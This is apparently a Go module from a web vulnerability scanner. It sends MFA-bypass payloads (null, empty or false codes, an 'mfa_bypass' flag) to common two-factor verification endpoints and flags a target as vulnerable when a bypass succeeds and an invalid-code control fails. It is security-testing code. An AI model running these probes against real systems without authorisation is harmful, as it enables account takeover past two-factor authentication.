package core

import (
	"context"
	"encoding/json"
	"fmt"
	"strings"
	"time"
)

type MFABypassResult = ProbeResult
type MFABypass struct {
	BaseModule
	Target  string
	results []MFABypassResult
}

func NewMFABypass(target string) *MFABypass {
	return &MFABypass{
		BaseModule: BaseModule{
			Client:     NewHTTPClient(10 * time.Second),
			MaxThreads: 5,
		},
		Target: EnsureHTTPPrefix(target),
	}
}

func (m *MFABypass) Execute(ctx context.Context) ([]MFABypassResult, error) {
	m.results = make([]MFABypassResult, 0)

	endpoints := []string{
		"/api/mfa/verify",
		"/mfa/verify",
		"/login/mfa",
		"/2fa/verify",
	}

	payloads := []string{
		`{"code": null}`,
		`{"code": ""}`,
		`{"code": false}`,
		`{"mfa_bypass": true}`,
		`{}`,
	}

	if err := runPool(ctx, m.MaxThreads, endpoints, func(ep string) {
		for _, p := range payloads {
			m.testMFA(ctx, ep, p)
		}
	}); err != nil {
		return m.results, err
	}

	if len(m.results) == 0 {
		m.Mu.Lock()
		m.results = append(m.results, MFABypassResult{
			Target: m.Target,
			Status: "inconclusive",
			Detail: "No MFA endpoint accepted a code-verification bypass payload on the tested endpoints.",
		})
		m.Mu.Unlock()
	}
	return m.results, nil
}

// mfaPositiveSignal parses the body as JSON and reports a strict positive
// authentication signal: success == true, authenticated == true, or a
// non-empty string token. Non-JSON bodies never signal success.
func mfaPositiveSignal(body []byte) bool {
	var parsed map[string]any
	if err := json.Unmarshal(body, &parsed); err != nil {
		return false
	}
	if errVal, hasErr := parsed["error"]; hasErr && mfaErrorVeto(errVal) {
		return false
	}
	if b, ok := parsed["success"].(bool); ok && b {
		return true
	}
	if b, ok := parsed["authenticated"].(bool); ok && b {
		return true
	}
	if s, ok := parsed["token"].(string); ok && strings.TrimSpace(s) != "" {
		return true
	}
	return false
}

// mfaErrorVeto reports whether a JSON "error" field value is non-null and
// non-empty, i.e. an actual error indicator.
func mfaErrorVeto(v any) bool {
	switch t := v.(type) {
	case nil:
		return false
	case string:
		return strings.TrimSpace(t) != ""
	case bool:
		return t
	default:
		return true
	}
}

func (m *MFABypass) testMFA(ctx context.Context, endpoint, payload string) {
	testURL := m.Target + endpoint

	probeReq, probeBody, probeStatus, ok := m.PostJSON(ctx, testURL, json.RawMessage(payload))
	if !ok {
		return
	}
	if probeStatus < 200 || probeStatus > 299 || !mfaPositiveSignal(probeBody) {
		return
	}

	// Differential control: the same endpoint with a deliberately invalid code
	// must fail where the probe payload succeeded. An endpoint that answers
	// identically to every request (echo/error pages) cannot demonstrate a
	// bypass.
	_, controlBody, controlStatus, ok := m.PostJSON(ctx, testURL, json.RawMessage(`{"code": "__firestarter_invalid_code__"}`))
	if !ok {
		return
	}
	if controlStatus == probeStatus &&
		normalizedCompactLower(string(controlBody)) == normalizedCompactLower(string(probeBody)) {
		return
	}
	if mfaPositiveSignal(controlBody) {
		// The invalid code was accepted too: the difference is not
		// failure-indicating.
		return
	}

	m.Mu.Lock()
	m.RecordPoC(probeReq, []byte(payload), fmt.Sprintf("MFA code-verification bypass demonstrated at: %s", testURL))
	m.results = append(m.results, MFABypassResult{
		Target: m.Target,
		Status: "vulnerable",
		Detail: fmt.Sprintf("MFA code-verification bypass at %s with payload: %s (an invalid code was rejected or answered differently)", testURL, payload),
	})
	m.Mu.Unlock()
}

func init() {
	registerSimpleModule("mfa_bypass_testing", "MFABypass", NewMFABypass)
}
